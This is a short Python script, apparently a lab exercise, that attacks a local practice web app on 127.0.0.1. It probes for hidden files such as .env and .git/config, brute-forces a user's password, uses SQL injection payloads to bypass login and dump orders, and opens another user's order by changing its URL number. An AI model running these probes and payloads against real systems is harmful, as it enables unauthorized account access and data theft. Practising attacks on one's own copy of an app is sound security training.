"""Simulated attack on your own copy of the app. The target is fixed to this machine on purpose."""
import http.cookiejar
import urllib.error
import urllib.parse
import urllib.request

TARGET = "http://127.0.0.1:5000"


def client():
    return urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))


def call(c, path, form=None):
    data = urllib.parse.urlencode(form).encode() if form else None
    try:
        with c.open(TARGET + path, data, timeout=5) as r:
            return r.status, r.read().decode().strip()
    except urllib.error.HTTPError as e:
        return e.code, ""


def main():
    c = client()
    print("1. Scan for hidden pages")
    for p in ("admin", "backup", ".env", ".git/config", "phpinfo.php", "wp-login.php", "config",
              "debug", "test", "old", "api/v1/users", "server-status"):
        call(c, "/" + p)

    print("2. Guess alice's password")
    for pw in ("123456", "password", "qwerty", "letmein", "welcome", "admin", "sunshine"):
        status, _ = call(c, "/login", {"username": "alice", "password": pw})
        print(f"   {pw:10} -> {status}")
        if status == 200:
            break

    print("3. SQL injection at login, no password needed")
    status, body = call(client(), "/login", {"username": "bob' --", "password": "x"})
    print(f"   -> {status} {body}")

    print("4. SQL injection in search, to read other people's orders")
    q = urllib.parse.quote("' OR '1'='1' --")
    print("   ->", *call(c, f"/orders?q={q}"))

    print("5. Open bob's order by changing the number in the URL")
    print("   ->", *call(c, "/orders/2"))


if __name__ == "__main__":
    main()
